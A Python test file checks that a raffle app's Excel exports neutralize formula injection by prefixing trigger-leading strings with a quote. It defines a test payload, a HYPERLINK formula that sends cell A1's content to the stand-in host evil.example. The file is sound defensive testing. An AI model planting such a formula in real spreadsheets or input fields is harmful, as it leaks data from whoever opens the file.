"""Tests for the spreadsheet formula-injection sanitizer (#992, audit F-3)."""

from datetime import date
from decimal import Decimal
from types import SimpleNamespace
from unittest.mock import patch

import pytest
from openpyxl import Workbook, load_workbook

from app.features.tombola.export.domain.export_file import ExportFile
from app.features.tombola.export.domain.formula_sanitizer import (
    sanitize_cell_value,
    sanitize_workbook,
)

HYPERLINK_PAYLOAD = '=HYPERLINK("https://evil.example/?x="&A1,"Klick")'


class TestSanitizeCellValue:
    """Single-value neutralization rules (OWASP CSV/formula injection)."""

    @pytest.mark.parametrize(
        "payload",
        [HYPERLINK_PAYLOAD, "@SUM(1)", "+1+1", "-1+1", "\tcmd", "\rcmd", "="],
    )
    def test_prefixes_strings_with_a_trigger_character(self, payload):
        """Every trigger-leading string is prefixed with a single quote."""
        assert sanitize_cell_value(payload) == "'" + payload

    @pytest.mark.parametrize("value", ["Preis", "", "a=b", "100 Euro", "'=already"])
    def test_leaves_harmless_strings_untouched(self, value):
        """Strings without a leading trigger (incl. already-prefixed ones) stay as they are."""
        assert sanitize_cell_value(value) == value

    @pytest.mark.parametrize(
        "value", [-5, -3.5, 0, 42, Decimal("-1.50"), date(2026, 12, 1), None, True]
    )
    def test_leaves_non_strings_untouched(self, value):
        """Numbers (including negative ones), dates and None are not strings and stay typed."""
        assert sanitize_cell_value(value) is value


class TestWorkbookRoundTrip:
    """The sanitized workbook stores payloads as text, not formulas, after save + load."""

    def test_payload_cells_are_stored_as_strings_and_numbers_stay_numbers(self):
        """A round-trip through openpyxl yields string cells for payloads and numeric cells for numbers."""
        wb = Workbook()
        ws = wb.active
        ws.append([HYPERLINK_PAYLOAD, "@SUM(1)", -5, 3.5, "Preis"])
        assert ws["A1"].data_type == "f"  # what openpyxl does without sanitizing

        sanitize_workbook(wb)

        loaded = load_workbook(ExportFile.from_workbook(wb, "x.xlsx", record_count=0).stream()).active
        assert loaded["A1"].data_type == "s"
        assert loaded["A1"].value == "'" + HYPERLINK_PAYLOAD
        assert loaded["B1"].data_type == "s"
        assert loaded["B1"].value == "'@SUM(1)"
        assert loaded["C1"].data_type == "n"
        assert loaded["C1"].value == -5
        assert loaded["D1"].value == 3.5
        assert loaded["E1"].value == "Preis"

    def test_export_file_sanitizes_every_workbook_it_serializes(self):
        """`ExportFile.from_workbook` applies the sanitizer, so no export can skip it."""
        wb = Workbook()
        wb.active.append([HYPERLINK_PAYLOAD])

        loaded = load_workbook(ExportFile.from_workbook(wb, "x.xlsx", record_count=0).stream()).active

        assert loaded["A1"].data_type == "s"
        assert loaded["A1"].value == "'" + HYPERLINK_PAYLOAD


class TestGeneratorsNeutralizeUserText:
    """The real export generators emit user-controlled text as inert strings."""

    def test_tuerchen_list_item_name(self, app):
        """A prize name holding a formula lands as a quoted string in the Türchen-Liste."""
        from app.features.tombola.export.domain.export_generators import (
            export_tuerchen_list,
        )

        assignment = SimpleNamespace(
            draw_date=date(2026, 12, 1),
            quantity=1,
            item=SimpleNamespace(name=HYPERLINK_PAYLOAD),
            winning_number=7,
            has_winner=True,
        )
        with app.app_context(), app.test_request_context("/"):
            export_file = export_tuerchen_list([assignment], 2026)

        ws = load_workbook(export_file.stream()).active
        assert ws["B2"].data_type == "s"
        assert ws["B2"].value == "'" + HYPERLINK_PAYLOAD
        assert ws["C2"].value == 7

    def test_druck_layout_item_name_and_website(self, app):
        """Prize name and donor website are both neutralized in the Druck-Layout."""
        from app.features.tombola.export.domain.export_generators_layout import (
            export_druck_layout,
        )

        donator = SimpleNamespace(id=1, website_url="@SUM(1)", logo_path=None)
        assignment = SimpleNamespace(
            draw_date=date(2026, 12, 1),
            quantity=1,
            item=SimpleNamespace(name=HYPERLINK_PAYLOAD, donator=donator),
        )
        with app.app_context(), app.test_request_context("/"), patch(
            "app.features.tombola.export.domain.export_generators_layout.render_donator_logo_image",
            return_value=None,
        ):
            export_file = export_druck_layout([assignment], 2026)

        ws = load_workbook(export_file.stream()).active
        assert ws["B2"].data_type == "s"
        assert ws["B2"].value == "'" + HYPERLINK_PAYLOAD
        assert ws["D2"].data_type == "s"
        assert ws["D2"].value == "'@SUM(1)"
        assert ws["C2"].value == 1

    def test_druck_layout_legacy_hyperlink_website_is_neutralised(self, app):
        """A website_url stored before the http(s) check (#1008 F-15) is exported as text, not a formula."""
        from app.features.tombola.export.domain.export_generators_layout import (
            export_druck_layout,
        )

        donator = SimpleNamespace(id=1, website_url=HYPERLINK_PAYLOAD, logo_path=None)
        assignment = SimpleNamespace(
            draw_date=date(2026, 12, 1), quantity=1, item=SimpleNamespace(name="Preis", donator=donator)
        )
        with app.app_context(), app.test_request_context("/"), patch(
            "app.features.tombola.export.domain.export_generators_layout.render_donator_logo_image",
            return_value=None,
        ):
            export_file = export_druck_layout([assignment], 2026)

        ws = load_workbook(export_file.stream()).active
        assert ws["D2"].data_type == "s"
        assert ws["D2"].value == "'" + HYPERLINK_PAYLOAD

    def test_shipping_list_notes_and_item_name(self, app, test_organization):
        """The audit's cited site (shipping_generator) neutralizes prize name, address and notes."""
        from flask import g

        from app.core.shared.db.org_engine import get_org_session
        from app.features.tombola.export.domain.shipping_generator import (
            export_shipping_list,
        )

        assignment = SimpleNamespace(
            winning_number=999_001,
            has_winner=True,
            draw_date=date(2026, 12, 1),
            address_snapshot={"street": "=1+1", "postal_code": "11111", "city": "Altstadt"},
            delivery_method="Versand",
            quantity=1,
            item=SimpleNamespace(name="-2+3", donator=SimpleNamespace(name="+Spender")),
            status="offen",
            notes=HYPERLINK_PAYLOAD,
        )
        with app.app_context(), app.test_request_context("/"):
            g.org_session = get_org_session(test_organization["id"])
            export_file = export_shipping_list([assignment], 2026)

        ws = load_workbook(export_file.stream()).active
        assert ws["A2"].value == "'-2+3"
        assert ws["B2"].value == "'+Spender"
        assert ws["C2"].value == 999_001
        assert ws["E2"].data_type == "s"
        assert ws["E2"].value == "'=1+1, 11111 Altstadt"
        assert ws["G2"].data_type == "s"
        assert ws["G2"].value == "'" + HYPERLINK_PAYLOAD
